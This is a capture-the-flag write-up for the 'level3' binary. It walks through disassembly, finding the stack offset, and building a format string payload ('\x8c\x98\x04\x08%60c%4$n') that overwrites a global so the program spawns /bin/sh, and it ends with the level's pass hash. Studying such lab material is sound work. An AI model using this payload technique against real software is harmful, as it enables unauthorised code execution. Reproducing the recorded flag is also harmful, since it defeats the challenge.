# Intro

This guide describes the process used to exploit a format string vulnerability in the `level3` executable. The vulnerability allows arbitrary memory modification using the `%n` format specifier in `printf`, ultimately leading to execution of `system("/bin/sh")`.

# Exploit

The `level3` binary contains a format string vulnerability inside a function that passes user input directly to `printf` without specifying a format string.

This allows an attacker to:

- read stack memory
- locate argument offsets
- write to arbitrary memory addresses using `%n`

The goal is to modify a global variable stored at `0x0804988c` so that its value becomes `64`, triggering a successful branch to `system("/bin/sh")`.

---

# Type of Exploit

## Format String Vulnerability

The vulnerability occurs because `printf` is called with user-controlled input:

```c
printf(buffer);
```

Instead of:

```c
printf("%s", buffer);
```

This allows format specifiers such as:

- `%x` → read stack values
- `%s` → read memory
- `%n` → write number of printed bytes to memory

---

# Step by Step

## Step 0 – Inspect Program Behavior

```bash
objdump -s -j .rodata ./level3
```

Output:

```bash
Contents of section .rodata:
 80485f8 03000000 01000200 57616974 20776861  ........Wait wha
 8048608 743f210a 002f6269 6e2f7368 00        t?!../bin/sh.  
```

```bash
objdump -d ./level3
```

Output

```asm
080484a4 <v>:
 80484a4:	55                   	push   %ebp
 80484a5:	89 e5                	mov    %esp,%ebp
 80484a7:	81 ec 18 02 00 00    	sub    $0x218,%esp
 80484ad:	a1 60 98 04 08       	mov    0x8049860,%eax
 80484b2:	89 44 24 08          	mov    %eax,0x8(%esp)
 80484b6:	c7 44 24 04 00 02 00 	movl   $0x200,0x4(%esp)
 80484bd:	00 
 80484be:	8d 85 f8 fd ff ff    	lea    -0x208(%ebp),%eax
 80484c4:	89 04 24             	mov    %eax,(%esp)
 80484c7:	e8 d4 fe ff ff       	call   80483a0 <fgets@plt>
 80484cc:	8d 85 f8 fd ff ff    	lea    -0x208(%ebp),%eax
 80484d2:	89 04 24             	mov    %eax,(%esp)
 80484d5:	e8 b6 fe ff ff       	call   8048390 <printf@plt>
 80484da:	a1 8c 98 04 08       	mov    0x804988c,%eax
 80484df:	83 f8 40             	cmp    $0x40,%eax
 80484e2:	75 34                	jne    8048518 <v+0x74>
 80484e4:	a1 80 98 04 08       	mov    0x8049880,%eax
 80484e9:	89 c2                	mov    %eax,%edx
 80484eb:	b8 00 86 04 08       	mov    $0x8048600,%eax
 80484f0:	89 54 24 0c          	mov    %edx,0xc(%esp)
 80484f4:	c7 44 24 08 0c 00 00 	movl   $0xc,0x8(%esp)
 80484fb:	00 
 80484fc:	c7 44 24 04 01 00 00 	movl   $0x1,0x4(%esp)
 8048503:	00 
 8048504:	89 04 24             	mov    %eax,(%esp)
 8048507:	e8 a4 fe ff ff       	call   80483b0 <fwrite@plt>
 804850c:	c7 04 24 0d 86 04 08 	movl   $0x804860d,(%esp)
 8048513:	e8 a8 fe ff ff       	call   80483c0 <system@plt>
 8048518:	c9                   	leave  
 8048519:	c3                   	ret 
```

The programm takes the user input using `fgets`, then passes it directly into `printf` argument. So instead of using it as `printf("%s", buf);` it uses `printf(buf);` which gives a the possibility of reading and writing to stack and memory.


The program reads user input using `fgets`, then passes it directly into `printf`.

Disassembly shows (shortend/summarized):

```asm
call fgets
call printf        ; vulnerable usage
cmp  $0x40, 0x0804988c
call system("/bin/sh")
```

The goal is to set:

```text
0x0804988c = 64 (0x40)
```

---

## Step 1 – Identify Stack Offset

The stack layout is analyzed using controlled input:

Example input:

```text
AAAA.%x.%x.%x.%x.%x
```

Observed output:

```text
AAAA.200.b7fd1ac0.b7ff37d0.41414141
```

The value `41414141` (`"AAAA"`) appears at position 4.

This confirms that the correct stack offset is:

```text
4
```

---

## Step 2 – Identify Target Address

The global variable used for the final comparison is located at:

```text
0x0804988c
```

This address will be overwritten using the `%n` specifier.

---

## Step 3 – Convert Address to Little-Endian

Because the binary uses the `elf32-i386` architecture, the address must be encoded in little-endian format:

| Address | Encoding |
|---|---|
| `0x0804988c` | `\x8c\x98\x04\x08` |

---

## Step 4 – Calculate Required Write Value

The target value is:

```text
64
```

Since the address itself contributes 4 bytes to the output, the remaining padding required is:

```text
60 characters
```

This is achieved using:

```text
%60c
```

---

## Step 5 – Construct Format String Payload

The payload is constructed using:

| Component | Purpose |
|---|---|
| `\x8c\x98\x04\x08` | Target memory address |
| `%60c` | Pads output to reach 64 characters |
| `%4$n` | Writes number of printed characters to 4th argument |

Final payload:

```text
\x8c\x98\x04\x08%60c%4$n
```

---

## Step 6 – Execute the Exploit

The payload is delivered to the program while keeping the input stream open using `cat`.

```bash
(python -c 'print("\x8c\x98\x04\x08" + "%60c" + "%4$n")'; cat) | ./level3
```

# Why the Exploit Works

The exploit succeeds because:

- `printf` uses user-controlled format strings
- `%n` allows arbitrary memory writes
- stack arguments can be controlled via input
- no input sanitization is performed

# Pass

```
b209ea91ad69ef36f2cf0fcbbc24c739fd10464cf545b20bea8572ebdc3c36fa
```


